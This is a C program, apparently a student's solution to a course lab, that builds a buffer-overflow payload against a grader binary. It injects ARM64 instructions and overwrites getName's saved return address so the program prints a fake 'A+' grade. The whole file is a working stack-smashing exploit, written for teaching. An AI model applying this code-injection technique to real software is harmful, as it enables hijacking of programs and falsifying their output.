/*--------------------------------------------------------------------*/
/* createdataAplus.c                                                  */
/* Produces a file called dataAplus that uses injected ARM64          */
/* instructions to print an A+ grade in the same format as the        */
/* grader's normal output. The injected instructions call puts with   */
/* a string stored in the name buffer, then return execution to the   */
/* original program before its thank-you message.                     */
/* Author: Lakshit Ahuja                                              */
/*--------------------------------------------------------------------*/

#include <stdio.h>
#include "miniassembler.h"

/*
 * Interactive behavior:
 * Accepts no command-line arguments and reads no input from stdin.
 * Writes a binary input payload to dataAplus, writes no output to
 * stdout, and returns 0 upon successful completion.
 */
int main(void) {
    FILE *psFile;
    size_t i, padding;
    unsigned long ulData, shellcode_addr, pc_addr;
    unsigned int uiData;
    char name[] = "Lakshit";
    char gradeStr[] = "A+ is your grade.";

    psFile = fopen("dataAplus", "w");

    /* Write name and null terminator, then pad */
    fwrite(name, sizeof(char), sizeof(name), psFile);
    padding = (4 - (sizeof(name) % 4)) % 4;
    for (i = 0; i < padding; i++) {
        putc('\0', psFile);
    }

    shellcode_addr = 0x420058UL + sizeof(name) + padding;

    /* adr x0, <A+ text> */
    pc_addr = shellcode_addr + 3U * sizeof(unsigned int);
    uiData = MiniAssembler_adr(0, pc_addr, shellcode_addr);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* bl 0x400670 (<puts@plt>) */
    pc_addr = shellcode_addr + 1U * sizeof(unsigned int);
    uiData = MiniAssembler_bl(0x400670, pc_addr);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* b 0x4008b0 (<main+84>) */
    pc_addr = shellcode_addr + 2U * sizeof(unsigned int);
    uiData = MiniAssembler_b(0x4008b0, pc_addr);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* write A+ text */
    fwrite(gradeStr, sizeof(char), sizeof(gradeStr), psFile);

    /* Pad before overwriting getName's x30 */
    for (i = 0; i < (48 - sizeof(name) - sizeof(gradeStr) - padding - 3U * sizeof(unsigned int)); i++) {
        putc('\0', psFile);
    }

    /* Overwrite getName's x30 */
    ulData = shellcode_addr;
    fwrite(&ulData, sizeof(unsigned long), 1, psFile);

    fclose(psFile);
    return 0;
}